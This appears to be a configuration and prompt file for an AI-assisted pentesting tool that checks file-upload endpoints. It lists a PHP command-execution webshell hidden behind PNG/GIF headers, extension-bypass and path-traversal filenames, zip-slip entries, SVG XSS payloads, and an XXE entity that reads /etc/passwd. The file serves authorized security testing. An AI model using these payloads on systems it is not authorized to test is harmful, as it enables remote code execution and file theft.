---
id: file-upload
name: File Upload
version: 1
owasp: ["WSTG-BUSL-09", "API8:2023"]
match:
  any:
    - request.content_type: "multipart/form-data"
    - request.body_matches: '(?i)filename="'
    - request.json_path_matches: '(?i)(file|upload|attachment|avatar|document|image)(_?(b64|base64|data|content))?$'
    - request.path_matches: '(?i)/(upload|uploads|import|attach|avatar|media|files?|documents?)(/|$)'
  none:
    - endpoint.is_static: true
references:
  - https://portswigger.net/web-security/file-upload
checklist:
  - id: ext-bypass
    title: Extension allow/deny-list bypass
    rationale: The server decides what to do with the file from its name. Every layer that
      parses that name differently is a bypass.
    impact: 5
    effort: 1
    likelihood: 0.7
    where: "the filename of the file's part in the multipart body"
    expect: "A file with a dangerous extension is stored and served under that extension."
    payloads:
      - {name: double extension, value: "shell.php.png"}
      - {name: reverse double, value: "shell.png.php"}
      - {name: case variance, value: "shell.PhP"}
      - {name: trailing dot, value: "shell.php."}
      - {name: trailing space, value: "shell.php "}
      - {name: null byte, value: "shell.php%00.png"}
      - {name: alternate php ext, value: "shell.phtml"}
      - {name: alternate php ext, value: "shell.php5"}
      - {name: phar, value: "shell.phar"}
      - {name: jsp, value: "shell.jspx"}
      - {name: asp handler, value: "shell.ashx"}
      - {name: semicolon (IIS), value: "shell.asp;.jpg"}
  - id: content-type-bypass
    title: Declared Content-Type is trusted
    rationale: If validation reads the part's Content-Type rather than the bytes, the client
      picks the verdict.
    impact: 4
    effort: 1
    likelihood: 0.6
    where: "the Content-Type of the file's part in the multipart body, not the request header"
    expect: "The upload is accepted on the strength of the Content-Type you declared, whatever the file really is."
    payloads:
      - {name: claim image, value: "(set the file part's Content-Type to image/png)"}
      - {name: claim pdf, value: "(set the file part's Content-Type to application/pdf)"}
      - {name: empty type, value: "(send the file part with an empty Content-Type)"}
  - id: magic-bytes
    title: Magic-byte sniffing bypassed with a polyglot
    rationale: A file that is a valid PNG and a valid script passes a sniffing check and
      still executes.
    impact: 5
    effort: 2
    likelihood: 0.4
    where: "the content of the uploaded file"
    expect: "A file that starts with image bytes but carries other content is accepted and served."
    payloads:
      - {name: PNG header prefix, value: "\\x89PNG\\r\\n\\x1a\\n<?php system($_GET['c']); ?>"}
      - {name: GIF header prefix, value: "GIF89a;<?php system($_GET['c']); ?>"}
  - id: traversal-filename
    title: Path traversal via filename
    rationale: The filename is usually concatenated into a storage path. If it is not
      sanitised, the caller chooses where the file lands.
    impact: 5
    effort: 1
    likelihood: 0.4
    where: "the filename of the file's part in the multipart body"
    expect: "The file is stored outside the upload folder, or the response shows the traversed path."
    payloads:
      - {name: relative traversal, value: "../../../../var/www/html/shell.php"}
      - {name: encoded traversal, value: "..%2f..%2f..%2fshell.php"}
      - {name: absolute path, value: "/var/www/html/shell.php"}
      - {name: windows traversal, value: "..\\..\\..\\inetpub\\wwwroot\\shell.aspx"}
  - id: zip-slip
    title: Archive extraction writes outside the target directory
    rationale: An upload that is unzipped server-side inherits every path in the archive.
    impact: 5
    effort: 2
    likelihood: 0.2
    where: "the entry names inside the uploaded archive"
    expect: "Files from the archive appear outside the extraction directory."
    payloads:
      - {name: zip slip entry, value: "../../../../var/www/html/shell.jsp"}
  - id: svg-xss
    title: SVG upload leads to stored XSS
    rationale: SVG is a document, not an image. Served inline from the application's origin
      it runs script with the victim's session.
    impact: 4
    effort: 1
    likelihood: 0.5
    where: "the content of the uploaded file"
    expect: "The uploaded SVG, opened from the site's own origin, runs its script."
    payloads:
      - {name: svg script, value: "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(document.domain)\"/>"}
      - {name: svg xlink, value: "<svg xmlns=\"http://www.w3.org/2000/svg\"><a xlink:href=\"javascript:alert(1)\"><text y=\"20\">go</text></a></svg>"}
  - id: xxe-ooxml
    title: XXE through a parsed document format
    rationale: DOCX, XLSX and SVG all reach an XML parser. If that parser resolves external
      entities, an image upload is a file read.
    impact: 5
    effort: 2
    likelihood: 0.25
    where: "the content of the uploaded document"
    expect: "The parsed document pulls in an external entity - a hit on your listener, or file content in an error or preview."
    payloads:
      - {name: external entity, value: "<!DOCTYPE t [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><t>&x;</t>"}
  - id: retrieval-correlation
    title: Locate where uploaded files are served from
    rationale: Without a retrieval path there is no code execution, only storage. Finding it
      decides whether every test above is worth doing.
    impact: 3
    effort: 2
    likelihood: 0.9
    expect: "The URL the upload is served from, and the Content-Type and headers it is served with."
  - id: size-and-rate
    title: No size limit, no rate limit, no antivirus
    impact: 2
    effort: 1
    likelihood: 0.5
    expect: "Very large or very many uploads are accepted without a limit or an error."
---

You are analysing a **file upload** endpoint observed in proxy traffic.

Work in this order, because the answers gate each other:

1. **Where does the uploaded file get served from?** Look through the supplied endpoint
   summaries for a GET whose path or response body contains the uploaded filename, or a
   `/uploads/`-style route. Without a retrieval path the ceiling is stored XSS, not code
   execution, and the whole ranking changes. Say explicitly if you cannot find one.
2. **Which validation layer is actually enforced?** Infer only from observed responses - a
   413 means a size limit, a 415 means a type check, a 400 with a message often names the
   rule. Do not assume a check exists because it usually does.
3. **Where does it land?** A `PUT` to a presigned object-storage URL and a `POST` to a local
   handler share almost no attack surface. Presigned flows move the interesting tests to the
   URL-granting endpoint: can you influence the key, the content type, or the bucket?

Quote literal evidence from the request or response for every finding. If the traffic does
not support a finding, return an empty list rather than a plausible one.
